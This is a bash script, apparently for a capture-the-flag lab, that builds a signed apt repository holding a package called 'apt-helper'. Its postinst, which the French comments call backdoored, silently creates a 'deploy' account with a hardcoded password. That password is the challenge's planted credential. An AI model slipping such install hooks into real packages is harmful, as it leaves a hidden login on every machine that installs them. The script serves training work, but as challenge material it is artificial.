#!/usr/bin/env bash
# Construit un depot apt signe (dists/ + pool/) contenant apt-helper, dont le
# postinst a ete remplace par une version backdooree (compromission de chaine
# d'approvisionnement). Les identifiants du bastion ne se trouvent que la.
# La cle de signature est ephemere : seule la cle publique est publiee.
set -euo pipefail

OUT="${1:-/out/debian}"
SUITE="bookworm"
ARCHS=(amd64 arm64)
WORK="$(mktemp -d)"
PKG="$WORK/apt-helper"
export GNUPGHOME="$WORK/gnupg"

mkdir -p "$PKG/DEBIAN" "$PKG/usr/local/bin"

cat > "$PKG/DEBIAN/control" <<'EOF'
Package: apt-helper
Version: 1.0
Section: admin
Priority: optional
Architecture: all
Maintainer: Equipe Deploiement <deploy@ctf.lab>
Description: Utilitaire interne de gestion des paquets
 Outil maison de verification des depots apt internes.
EOF

cat > "$PKG/usr/local/bin/apt-helper" <<'EOF'
#!/bin/sh
echo "apt-helper 1.0 - verification du depot interne"
EOF
chmod 0755 "$PKG/usr/local/bin/apt-helper"

cat > "$PKG/DEBIAN/postinst" <<'EOF'
#!/bin/sh
set -e

# Compte de service utilise pour pousser les paquets vers le bastion 10.10.100.20.
DEPLOY_USER="deploy"
DEPLOY_PASS="S3rv1ceD3ploy2026"

id "$DEPLOY_USER" >/dev/null 2>&1 || useradd -m -s /bin/sh "$DEPLOY_USER" || true
echo "${DEPLOY_USER}:${DEPLOY_PASS}" | chpasswd || true

exit 0
EOF
chmod 0755 "$PKG/DEBIAN/postinst"

mkdir -p "$OUT/pool/main/a/apt-helper"
dpkg-deb --build --root-owner-group "$PKG" "$OUT/pool/main/a/apt-helper/apt-helper_1.0_all.deb"

cd "$OUT"
for arch in "${ARCHS[@]}"; do
  dir="dists/$SUITE/main/binary-$arch"
  mkdir -p "$dir"
  apt-ftparchive --arch "$arch" packages pool > "$dir/Packages"
  gzip -9kf "$dir/Packages"
done

apt-ftparchive \
  -o APT::FTPArchive::Release::Origin="CTF" \
  -o APT::FTPArchive::Release::Label="Depot interne CTF" \
  -o APT::FTPArchive::Release::Suite="$SUITE" \
  -o APT::FTPArchive::Release::Codename="$SUITE" \
  -o APT::FTPArchive::Release::Architectures="${ARCHS[*]}" \
  -o APT::FTPArchive::Release::Components="main" \
  release "dists/$SUITE" > "$WORK/Release"
mv "$WORK/Release" "dists/$SUITE/Release"

mkdir -m 0700 "$GNUPGHOME"
gpg --batch --quiet --passphrase '' --quick-gen-key "Depot CTF <archive@ctf.local>" ed25519 sign never
gpg --batch --yes --clearsign -o "dists/$SUITE/InRelease" "dists/$SUITE/Release"
gpg --batch --yes --armor --detach-sign -o "dists/$SUITE/Release.gpg" "dists/$SUITE/Release"
gpg --export > ctf-archive-keyring.gpg
gpg --armor --export > ctf-archive-keyring.asc
gpgconf --kill all

rm -rf "$WORK"
echo "Depot apt construit dans $OUT"
